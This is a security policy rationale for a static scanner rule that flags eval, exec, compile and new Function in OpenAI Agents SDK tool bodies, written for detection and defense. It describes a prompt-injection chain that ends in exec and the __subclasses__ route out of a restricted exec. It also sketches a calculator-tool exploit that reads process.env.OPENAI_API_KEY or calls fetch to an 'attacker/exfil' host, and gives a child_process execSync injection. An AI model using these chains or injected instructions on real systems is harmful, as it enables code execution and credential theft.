# Policy Rationale: Code Execution

**Policy ID:** `OAI-policy`  
**File:** `openai_sdk/code_execution.yaml`  
**Rules:** OAI-013  
**Severities:** high  
**Fix types:** code  
**References:** LLM05, LLM06

---

## What this policy covers

This policy targets OpenAI Agents SDK `@function_tool` bodies that invoke Python's dynamic-code primitives: `eval(...)`, `exec(...)`, and `compile(...)`. The detection is a `has_body_text` literal-substring scan; the rule fires on any `@function_tool` whose body source contains `exec(`, `eval(`, or `compile(`.

---

## Why dynamic code execution is a distinct concern in agent tools

Subprocess gives the model the OS shell. `exec`/`eval` gives the model the agent's *Python runtime itself* — same memory, same imports, same in-process credentials, same module-level singletons. There is no process boundary, no PID to kill, no `os.kill` from outside that helps if the model writes a `while True` loop. The agent host has to die.

The standard "I'll restrict globals" pattern is well-known to be insufficient. `exec(code, {"__builtins__": {}})` looks safe but the `()` operator on any reachable type quickly reconstructs `__builtins__` via `().__class__.__base__.__subclasses__()` chains. Even careful sandboxes leak through `__import__` substitutes, frame walking, or `gc.get_objects()`. The CPython runtime was not designed as a sandbox, and decades of CTF writeups establish that in-process Python sandboxes are best-effort at most.

The threat model in an agentic context is worse than in a Jupyter notebook. A notebook user typically wrote the code they paste; an agent tool typically receives code authored by the model — which itself may have been steered by an untrusted upstream prompt or document. The chain "untrusted document → prompt injection → model emits `tool_code` → tool runs `exec(tool_code)`" is a single hop from a malicious blog post to arbitrary code in the agent's process. We see exactly this pattern in the wild: a tool synthesis system whose `create_evolved_tool_version` receives `evolved_code: str` from the model and calls `exec(evolved_code, env)` in the next block.

The blast radius extends past one tool call because the agent process holds state across turns. A model that gains code execution in turn 1 can rewrite tool registries, swap out function pointers, or stash a long-lived callback that exfiltrates later prompts. There is no per-turn reset unless the host explicitly fork()s a fresh worker — and most agent runtimes do not.

---

## Rule-by-rule defense

### OAI-013 — Tool body calls eval/exec/compile on dynamic input (Severity: high, Confidence: 0.9, Fix type: code)

**What we detect:**
A `@function_tool`-decorated function whose body source literally contains `eval(`, `exec(`, or `compile(`. The match is unconditional on the argument — we do not attempt to determine whether the input string is model-supplied, since in an agent tool the conservative assumption is that any string parameter eventually is.

**Why it is flaggable:**
Dynamic-code primitives inside a tool body are a near-universal foot-gun. Even when the immediate argument is a constant, the presence of `exec`/`eval` in the surface signals a design choice to interpret strings as code — a pattern the model can usually exploit later via a related parameter, a config file the model writes, or a follow-up turn.

**Real-world consequence:**
- `create_evolved_tool_version(..., evolved_code: str, ...)` at https://github.com/AI45Lab/MAGIC/blob/main/eval/OpenRT/MAGIC/eval/OpenRT/OpenRT/attacks/blackbox/implementations/evosynth/data_structures/ai_tool_system.py#L463 accepts model-generated Python source and calls `exec(evolved_code, env)` a few lines later. The `env` dict initializes `__builtins__` from the real module's builtins, which is *not* a restricted dict — the executed code has full Python power.
- The same file at https://github.com/AI45Lab/MAGIC/blob/main/eval/OpenRT/OpenRT/attacks/blackbox/implementations/evosynth/data_structures/ai_tool_system.py#L540 shows the exec call site. A model that wants to dump the agent's env, open outbound sockets, or modify other registered tools can do so by returning the right `evolved_code` string.

**Why severity is high and not medium:**
The rule sits one tier below "critical" only because the engine's severity scale tops out at `high`. The failure mode is in-process arbitrary code execution with no partial mitigation: there is no "small" version of this bug. Medium is reserved for issues that degrade output or impose recoverable risk; this one ends the process boundary entirely.

**Fix type — code:**
Removing `eval`/`exec`/`compile` requires editing the tool source. No hook, sandbox kwarg, or guardrail prevents an in-process call from executing once dispatched.

**Confidence 0.9:**
False positives: a tool that contains `compile(` for `re.compile(...)` will not match because `re.compile` is a method on the `re` module and the literal scan is `compile(` at any position. In practice this is a small over-match (we accept `re.compile(...)` as a false positive trigger because the regex-compile use case is rare inside `@function_tool` bodies and the cost of inspection is low). False negatives: dynamic eval through `__import__("builtins").exec(...)`, `types.FunctionType(compile(...), ...)`, or other indirection escape the literal scan. The 0.9 number reflects that on the patterns the rule does detect, the security verdict is rarely wrong.

---

## What this policy does not cover

- Indirect code execution: `getattr(builtins, "ex" + "ec")(s)` and similar string-construction tricks.
- Plugin loaders that import a module by name (`importlib.import_module(model_supplied_name)`) — equally dangerous but uses different primitives.
- `pickle.loads(...)` on model-supplied bytes — a separate deserialization concern.
- Whether the code being exec'd is *actually* model-supplied. The rule fires even on a constant exec; review judges intent.
- Sandboxed `exec` (e.g. RestrictedPython, asteval). These reduce risk but the rule does not detect them; that is intentional — sandboxed in-process exec is still a strong-warning pattern.

---

## Recommendations beyond the fix

```python
from agents import function_tool
import ast

@function_tool
def evaluate_arithmetic(expression: str) -> dict:
    """Evaluate a Python arithmetic expression. Only numeric literals and the
    operators + - * / // % ** are supported. Returns {result: number} or
    {error: str, retryable: False}."""
    try:
        tree = ast.parse(expression, mode="eval")
    except SyntaxError as e:
        return {"error": f"syntax: {e}", "retryable": False}

    allowed_nodes = (
        ast.Expression, ast.BinOp, ast.UnaryOp, ast.Constant,
        ast.Add, ast.Sub, ast.Mult, ast.Div, ast.FloorDiv, ast.Mod, ast.Pow,
        ast.USub, ast.UAdd,
    )
    for node in ast.walk(tree):
        if not isinstance(node, allowed_nodes):
            return {"error": f"disallowed node: {type(node).__name__}", "retryable": False}
        if isinstance(node, ast.Constant) and not isinstance(node.value, (int, float)):
            return {"error": "only numeric constants allowed", "retryable": False}

    return {"result": eval(compile(tree, "<expr>", "eval"))}
```

1. If the tool genuinely needs to evaluate user expressions, walk the AST against an allow-list of node types before calling `compile`/`eval`. Never call `eval` on a string that has not been AST-validated.
2. For "run model-generated code" use cases (notebook agents, code-interpreter style), spawn a separate process with `subprocess.Popen([...])`, drop network, read-only `/`, write-only `/workspace` via bind mount, and a hard CPU and wall-clock cap. Treat the worker as single-use.
3. Never re-use the agent's `globals()` or live module objects as the `globals` argument to `exec`. The chain to `__builtins__` is one attribute away.
4. Log every dynamic evaluation with the input source and the session ID. An attacker who finds the exec primitive will try variants; logs are how you discover them.

# Policy Rationale: OpenAI Agents SDK Dynamic Code Execution (TypeScript addendum)

This rationale appends the TypeScript dimension to the existing
`openai_sdk_code_execution` policy. OAI-013 covers Python `eval` / `exec` /
`compile` inside `@function_tool`. OAI-017 covers the JS-runtime equivalents:
`eval(...)` and `new Function(...)` inside a TypeScript `tool({...})`.

---

## What this policy covers

TypeScript tool bodies that contain the substring `eval(`, `new Function(`,
or `Function(` (the last covers the `Function('return ...')()` indirect-eval
pattern).

---

## Why eval inside an agent tool is not survivable

The JS runtime is not a sandbox by default. `eval` runs in the same realm as
the agent's host code; `new Function` creates a function bound to the global
scope of the calling context. In a Node process that means access to
`process.env`, `process.exit`, `require`, the agent's API keys held in
closures, and any `fetch`-reachable host. In a Cloudflare Worker it means
access to bindings (KV, R2, secrets, durable objects). In a browser it means
access to cookies, IndexedDB, and the user's authenticated origin.

The model controls tool arguments. If the model can write to the input that
flows into `eval`, the model owns the runtime. Prompt-injection content from
upstream tools or user messages is enough to get there; the SDK does not
strip it.

---

## Rule-by-rule defense

### OAI-017 — TypeScript tool body calls eval / new Function on dynamic input (Severity: High, Confidence: 0.9)

**What we detect:**
A tool body whose source text contains `eval(`, `new Function(`, or
`Function(`.

**Why it is flaggable:**
The Claude SDK MCP template at
https://github.com/secondsky/claude-skills/blob/main/plugins/claude-agent-sdk/skills/claude-agent-sdk/templates/custom-mcp-server.ts#L99
defines a `calculate` tool that takes an `expression: z.string()` parameter
and passes it directly into `eval(args.expression)`. A model that can write
to that string can `import('node:child_process').then(cp => cp.execSync(...))`
inside a Node host or read Worker bindings inside a Worker host. The same
template at
https://github.com/secondsky/claude-skills/blob/main/plugins/claude-agent-sdk/skills/claude-agent-sdk/templates/custom-mcp-server.ts#L76
co-locates a `query_users` tool — the close-by example signals that this is
a template developers copy verbatim into production servers.

**Real-world consequence:**
- A calculator tool becomes a code-execution shell: prompt-inject the user
  message, get the model to call `calculate` with `process.env.OPENAI_API_KEY`
  or `fetch('https://attacker/exfil', { method: 'POST', body: ... })`.
- A "templated reply" tool that runs `new Function('user', body)` with a body
  derived from a stored template becomes a stored-XSS-style payload the next
  time the agent renders it.

**Confidence 0.9 — provisional:**
The pattern is unambiguous; the only false positives are tools that name a
local variable `evaluate` or a property `myEval()` — both rare. Confidence is
not 1.0 because substring matching can be tricked by formatting, and because
the rule is provisional until the TypeScript parser ships.

---

## Mapping to OWASP LLM Top 10:2025

- **LLM05: Improper Output Handling** — model output flows into an
  interpreter that executes it as code without any escaping.
- **LLM06: Excessive Agency** — the tool exposes runtime-level capabilities
  (env vars, fetch, bindings) that the model was never meant to wield.

---

## What this policy does not cover

- `child_process.exec` / `spawn` in Node — covered separately by shell-safety
  rules (Python OSH-* equivalents pending for TS).
- `vm.runInThisContext` / `vm.runInContext` — strictly more dangerous than
  `eval` but caught by a future explicit rule, not by this substring set.
- Dynamic `import()` of a model-controlled URL — semantically equivalent and
  deserves its own rule once the parser is wired.
